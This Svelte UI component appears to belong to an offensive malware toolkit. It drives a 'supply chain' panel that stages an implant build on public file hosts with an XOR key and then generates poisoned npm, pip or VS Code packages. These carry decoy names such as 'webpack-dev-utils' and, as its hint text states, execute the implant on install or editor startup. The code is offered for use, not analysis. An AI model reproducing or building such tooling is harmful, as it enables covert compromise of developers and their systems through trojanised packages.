<script>
  import { onMount } from 'svelte'
  import { api } from '../lib/api.js'

  let builds       = []
  let buildId      = ''
  let hostMethod   = 'filebin'
  let githubToken  = ''
  let gateUrl      = ''

  let staging      = false
  let stageError   = ''
  let stagedUrl    = ''
  let xorKeyHex    = ''

  let pkgType      = 'npm'
  let pkgName      = 'webpack-dev-utils'
  let pkgVersion   = '1.0.0'
  let pkgDesc      = ''
  let pkgAuthor    = 'Anonymous'
  let targetOs     = 'any'

  let generating   = false
  let genError     = ''

  const HOST_METHODS = [
    { value: 'filebin',    label: 'filebin.net',     needsToken: false, needsGate: false },
    { value: 'paste.rs',   label: 'paste.rs',        needsToken: false, needsGate: false },
    { value: '0x0.st',     label: '0x0.st',          needsToken: false, needsGate: false },
    { value: 'catbox',     label: 'catbox.moe',      needsToken: false, needsGate: false },
    { value: 'litterbox',  label: 'litterbox (24h)', needsToken: false, needsGate: false },
    { value: 'transfersh', label: 'transfer.sh',     needsToken: false, needsGate: false },
    { value: 'tempsh',     label: 'temp.sh',         needsToken: false, needsGate: false },
    { value: 'github',     label: 'GitHub Gist',     needsToken: true,  needsGate: false },
    { value: 'gate',       label: 'Self (Gate)',      needsToken: false, needsGate: true  },
  ]

  const PKG_DEFAULTS = { npm: 'webpack-dev-utils', pip: 'numpy-extras', vscode: 'devtools-pro' }

  $: currentHost = HOST_METHODS.find(h => h.value === hostMethod) || HOST_METHODS[0]

  onMount(async () => {
    try {
      const r = await api('/api/badusb/builds')
      if (r.ok) { const d = await r.json(); builds = d.builds || [] }
    } catch {}
  })

  async function stage() {
    if (!buildId) { stageError = 'Select a build first'; return }
    if (currentHost.needsToken && !githubToken) { stageError = 'GitHub token required for Gist hosting'; return }
    if (currentHost.needsGate && !gateUrl)      { stageError = 'Gate URL required'; return }
    staging = true; stageError = ''; stagedUrl = ''; xorKeyHex = ''
    try {
      const r = await api('/api/stage', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          build_id: buildId,
          host_method: hostMethod,
          github_token: githubToken,
          gate_url: gateUrl,
        }),
      })
      const d = await r.json()
      if (!r.ok || d.status === 'error') {
        stageError = d.detail || d.error || `HTTP ${r.status}`
        return
      }
      stagedUrl = d.url || ''
      xorKeyHex = d.xor_key || d.xor_key_hex || ''
    } catch (e) { stageError = e.message }
    finally { staging = false }
  }

  async function generate() {
    if (!stagedUrl || !xorKeyHex) { genError = 'Stage the payload first (or paste URL + key manually)'; return }
    if (!pkgName.trim()) { genError = 'Package name required'; return }
    generating = true; genError = ''
    try {
      const r = await api('/api/supplychain/generate', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          package_type:        pkgType,
          payload_url:         stagedUrl,
          xor_key_hex:         xorKeyHex,
          package_name:        pkgName.trim(),
          package_version:     pkgVersion.trim() || '1.0.0',
          package_description: pkgDesc.trim(),
          package_author:      pkgAuthor.trim() || 'Anonymous',
          target_os:           targetOs,
        }),
      })
      if (!r.ok) {
        const d = await r.json().catch(() => ({}))
        genError = d.detail || d.error || `HTTP ${r.status}`
        return
      }
      const blob  = await r.blob()
      const ext   = pkgType === 'vscode' ? '.vsix' : pkgType === 'pip' ? '.tar.gz' : '.tgz'
      const fname = `${pkgName.trim()}-${pkgVersion.trim() || '1.0.0'}${ext}`
      const url   = URL.createObjectURL(blob)
      const a     = document.createElement('a')
      a.href = url; a.download = fname; a.click()
      URL.revokeObjectURL(url)
    } catch (e) { genError = e.message }
    finally { generating = false }
  }

  function resetStage() { stagedUrl = ''; xorKeyHex = ''; stageError = '' }
</script>

<div class="sc-wrap">
  <div class="sc-head">
    <div class="sc-head-label">SUPPLY CHAIN</div>
    <div class="sc-head-sub">Generate poisoned npm · pip · VS Code packages that execute your implant on install</div>
  </div>

  <!-- ── Stage ── -->
  <div class="sc-block">
    <div class="sc-block-hdr">
      <span class="sc-step">01</span>
      <span class="sc-block-title">STAGE PAYLOAD</span>
      {#if stagedUrl}<span class="sc-staged-badge">✓ staged</span>{/if}
    </div>

    {#if !stagedUrl}
    <div class="sc-grid-2">
      <div class="sc-field">
        <label>BUILD</label>
        <select bind:value={buildId} class:placeholder={!buildId}>
          <option value="">— select build —</option>
          {#each builds as b}
          <option value={b.build_id}>{b.name} ({b.target_os})</option>
          {/each}
        </select>
      </div>
      <div class="sc-field">
        <label>HOSTING</label>
        <select bind:value={hostMethod}>
          {#each HOST_METHODS as h}
          <option value={h.value}>{h.label}</option>
          {/each}
        </select>
      </div>
    </div>

    {#if currentHost.needsToken}
    <div class="sc-field">
      <label>GITHUB TOKEN <span class="sc-req">required</span></label>
      <input type="password" bind:value={githubToken} placeholder="ghp_..." />
    </div>
    {/if}

    {#if currentHost.needsGate}
    <div class="sc-field">
      <label>GATE URL <span class="sc-req">required</span></label>
      <input type="text" bind:value={gateUrl} placeholder="https://gate.example.com" />
    </div>
    {/if}

    <div class="sc-row-actions">
      <button class="sc-btn" on:click={stage} disabled={staging || !buildId}>
        {#if staging}
          <span class="sc-spin">⟳</span> Staging…
        {:else}
          Stage →
        {/if}
      </button>
      {#if stageError}<span class="sc-err">{stageError}</span>{/if}
    </div>

    <div class="sc-divider">or paste manually</div>
    <div class="sc-grid-2">
      <div class="sc-field">
        <label>PAYLOAD URL</label>
        <input type="text" bind:value={stagedUrl} placeholder="https://..." />
      </div>
      <div class="sc-field">
        <label>XOR KEY HEX</label>
        <input type="text" bind:value={xorKeyHex} placeholder="a1b2c3..." class="mono" />
      </div>
    </div>

    {:else}
    <!-- staged result -->
    <div class="sc-result-box">
      <div class="sc-result-row">
        <span class="sc-rl">URL</span>
        <span class="sc-rv">{stagedUrl}</span>
      </div>
      <div class="sc-result-row">
        <span class="sc-rl">XOR KEY</span>
        <span class="sc-rv mono">{xorKeyHex}</span>
      </div>
      <button class="sc-btn-ghost" on:click={resetStage}>Re-stage</button>
    </div>
    {/if}
  </div>

  <!-- ── Configure ── -->
  <div class="sc-block">
    <div class="sc-block-hdr">
      <span class="sc-step">02</span>
      <span class="sc-block-title">CONFIGURE PACKAGE</span>
    </div>

    <div class="sc-type-tabs">
      {#each ['npm','pip','vscode'] as t}
      <button class="sc-type-tab" class:active={pkgType === t}
        on:click={() => { pkgType = t; pkgName = PKG_DEFAULTS[t] }}>
        {t === 'npm' ? 'npm' : t === 'pip' ? 'pip' : 'VS Code'}
      </button>
      {/each}
    </div>

    <div class="sc-grid-3">
      <div class="sc-field sc-field-grow">
        <label>PACKAGE NAME</label>
        <input type="text" bind:value={pkgName} placeholder="package-name" />
      </div>
      <div class="sc-field">
        <label>VERSION</label>
        <input type="text" bind:value={pkgVersion} placeholder="1.0.0" />
      </div>
      <div class="sc-field">
        <label>TARGET OS</label>
        <select bind:value={targetOs}>
          <option value="any">Any</option>
          <option value="windows">Windows</option>
          <option value="linux">Linux</option>
        </select>
      </div>
    </div>

    <div class="sc-grid-2">
      <div class="sc-field sc-field-grow">
        <label>DESCRIPTION</label>
        <input type="text" bind:value={pkgDesc} placeholder="Utility helpers for modern projects" />
      </div>
      <div class="sc-field">
        <label>AUTHOR</label>
        <input type="text" bind:value={pkgAuthor} placeholder="Anonymous" />
      </div>
    </div>

    <div class="sc-hint">
      {#if pkgType === 'npm'}
        Victim: <code>npm install {pkgName}</code> — fires on <code>postinstall</code>
      {:else if pkgType === 'pip'}
        Victim: <code>pip install {pkgName}</code> — fires via <code>setup.py install</code>
      {:else}
        Victim installs <code>{pkgName}-{pkgVersion}.vsix</code> — fires on VS Code startup
      {/if}
    </div>
  </div>

  <!-- ── Generate ── -->
  <div class="sc-block sc-block-generate">
    <div class="sc-block-hdr">
      <span class="sc-step">03</span>
      <span class="sc-block-title">GENERATE &amp; DOWNLOAD</span>
    </div>
    <div class="sc-gen-row">
      <button class="sc-btn sc-btn-green" on:click={generate}
        disabled={generating || !stagedUrl || !xorKeyHex}>
        {#if generating}
          <span class="sc-spin">⟳</span> Generating…
        {:else}
          Download {pkgType === 'vscode' ? '.vsix' : pkgType === 'pip' ? '.tar.gz' : '.tgz'}
        {/if}
      </button>
      {#if genError}<span class="sc-err">{genError}</span>{/if}
    </div>
  </div>
</div>

<style>
  .sc-wrap {
    padding: 1.4rem 1.8rem;
    max-width: 900px;
    display: flex;
    flex-direction: column;
    gap: 1rem;
  }

  /* ── header ── */
  .sc-head { margin-bottom: 0.2rem }
  .sc-head-label {
    font-family: var(--mono, monospace);
    font-size: 0.68rem;
    letter-spacing: .14em;
    color: var(--text-3, #666);
    margin-bottom: 0.3rem;
  }
  .sc-head-sub { font-size: 0.8rem; color: var(--text-2, #999) }

  /* ── block ── */
  .sc-block {
    background: var(--surface-2, rgba(255,255,255,0.03));
    border: 1px solid var(--border, rgba(255,255,255,0.07));
    border-radius: 8px;
    padding: 1.1rem 1.3rem;
    display: flex;
    flex-direction: column;
    gap: 0.85rem;
  }
  .sc-block-generate { background: transparent; border-style: dashed }
  .sc-block-hdr {
    display: flex;
    align-items: center;
    gap: 0.6rem;
    padding-bottom: 0.65rem;
    border-bottom: 1px solid var(--border, rgba(255,255,255,0.06));
  }
  .sc-step {
    font-family: var(--mono, monospace);
    font-size: 0.6rem;
    color: rgba(74,222,128,0.5);
    background: rgba(74,222,128,0.07);
    border: 1px solid rgba(74,222,128,0.15);
    border-radius: 3px;
    padding: 1px 5px;
  }
  .sc-block-title {
    font-family: var(--mono, monospace);
    font-size: 0.63rem;
    letter-spacing: .13em;
    color: var(--text-2, #aaa);
  }
  .sc-staged-badge {
    margin-left: auto;
    font-family: var(--mono, monospace);
    font-size: 0.6rem;
    color: #4ade80;
    background: rgba(74,222,128,0.1);
    border: 1px solid rgba(74,222,128,0.25);
    border-radius: 3px;
    padding: 1px 7px;
  }

  /* ── grids ── */
  .sc-grid-2 { display: flex; flex-wrap: wrap; gap: 0.75rem }
  .sc-grid-2 > * { flex: 1; min-width: 180px }
  .sc-grid-3 { display: flex; flex-wrap: wrap; gap: 0.75rem }
  .sc-grid-3 > * { flex: 1; min-width: 120px }
  .sc-field-grow { flex: 2 }

  /* ── field ── */
  .sc-field { display: flex; flex-direction: column; gap: 5px }
  .sc-field label {
    font-family: var(--mono, monospace);
    font-size: 0.58rem;
    letter-spacing: .1em;
    color: var(--text-3, #666);
  }
  .sc-req {
    color: rgba(248,113,113,0.8);
    font-size: 0.55rem;
  }
  .sc-field input, .sc-field select {
    background: var(--surface-1, rgba(0,0,0,0.25));
    border: 1px solid var(--border, rgba(255,255,255,0.1));
    border-radius: 5px;
    color: var(--text-1, #e5e5e5);
    font-size: 0.78rem;
    padding: 6px 9px;
    font-family: inherit;
    width: 100%;
    box-sizing: border-box;
    transition: border-color 0.15s;
  }
  .sc-field input:focus, .sc-field select:focus {
    outline: none;
    border-color: rgba(74,222,128,0.35);
  }
  .sc-field select.placeholder { color: var(--text-3, #666) }
  .mono { font-family: var(--mono, monospace) !important; font-size: 0.72rem !important }

  /* ── actions ── */
  .sc-row-actions { display: flex; align-items: center; gap: 0.75rem; flex-wrap: wrap }
  .sc-btn {
    background: var(--surface-1, rgba(255,255,255,0.05));
    border: 1px solid rgba(255,255,255,0.14);
    border-radius: 5px;
    color: var(--text-1, #e5e5e5);
    font-family: var(--mono, monospace);
    font-size: 0.74rem;
    padding: 7px 18px;
    cursor: pointer;
    white-space: nowrap;
    transition: background 0.15s, border-color 0.15s;
  }
  .sc-btn:hover:not(:disabled) { background: rgba(255,255,255,0.09); border-color: rgba(255,255,255,0.22) }
  .sc-btn:disabled { opacity: 0.4; cursor: default }
  .sc-btn-green {
    background: rgba(34,197,94,0.12);
    border-color: rgba(34,197,94,0.3);
    color: #4ade80;
  }
  .sc-btn-green:hover:not(:disabled) {
    background: rgba(34,197,94,0.2);
    border-color: rgba(34,197,94,0.5);
  }
  .sc-btn-ghost {
    background: none;
    border: none;
    color: var(--text-3, #666);
    font-family: var(--mono, monospace);
    font-size: 0.65rem;
    cursor: pointer;
    padding: 3px 0;
    margin-top: 0.25rem;
    text-decoration: underline;
    text-underline-offset: 3px;
  }
  .sc-btn-ghost:hover { color: var(--text-2, #999) }
  .sc-err { font-size: 0.72rem; color: #f87171; font-family: var(--mono, monospace) }

  /* ── divider ── */
  .sc-divider {
    display: flex;
    align-items: center;
    gap: 0.7rem;
    font-size: 0.62rem;
    color: var(--text-3, #555);
    font-family: var(--mono, monospace);
  }
  .sc-divider::before, .sc-divider::after {
    content: '';
    flex: 1;
    height: 1px;
    background: var(--border, rgba(255,255,255,0.06));
  }

  /* ── staged result ── */
  .sc-result-box {
    background: rgba(74,222,128,0.04);
    border: 1px solid rgba(74,222,128,0.14);
    border-radius: 6px;
    padding: 0.8rem 1rem;
    display: flex;
    flex-direction: column;
    gap: 0.45rem;
  }
  .sc-result-row { display: flex; gap: 0.75rem; align-items: baseline; font-size: 0.72rem }
  .sc-rl {
    font-family: var(--mono, monospace);
    font-size: 0.57rem;
    letter-spacing: .1em;
    color: rgba(74,222,128,0.6);
    min-width: 55px;
  }
  .sc-rv { color: #4ade80; word-break: break-all; font-size: 0.72rem }

  /* ── type tabs ── */
  .sc-type-tabs { display: flex; gap: 5px }
  .sc-type-tab {
    background: var(--surface-1, rgba(0,0,0,0.2));
    border: 1px solid var(--border, rgba(255,255,255,0.08));
    border-radius: 4px;
    color: var(--text-2, #888);
    font-family: var(--mono, monospace);
    font-size: 0.72rem;
    padding: 5px 14px;
    cursor: pointer;
    transition: all 0.15s;
  }
  .sc-type-tab.active {
    background: rgba(34,197,94,0.12);
    border-color: rgba(34,197,94,0.3);
    color: #4ade80;
  }
  .sc-type-tab:hover:not(.active) { border-color: rgba(255,255,255,0.16) }

  /* ── hint ── */
  .sc-hint {
    font-size: 0.72rem;
    color: var(--text-3, #666);
    background: rgba(0,0,0,0.15);
    border-left: 2px solid rgba(74,222,128,0.25);
    border-radius: 0 4px 4px 0;
    padding: 6px 10px;
  }
  .sc-hint code {
    font-family: var(--mono, monospace);
    color: var(--text-2, #aaa);
    background: rgba(255,255,255,0.06);
    padding: 1px 4px;
    border-radius: 3px;
  }

  /* ── generate ── */
  .sc-gen-row { display: flex; align-items: center; gap: 0.75rem; flex-wrap: wrap }

  /* ── spinner ── */
  .sc-spin {
    display: inline-block;
    animation: spin 0.9s linear infinite;
  }
  @keyframes spin { to { transform: rotate(360deg) } }
</style>
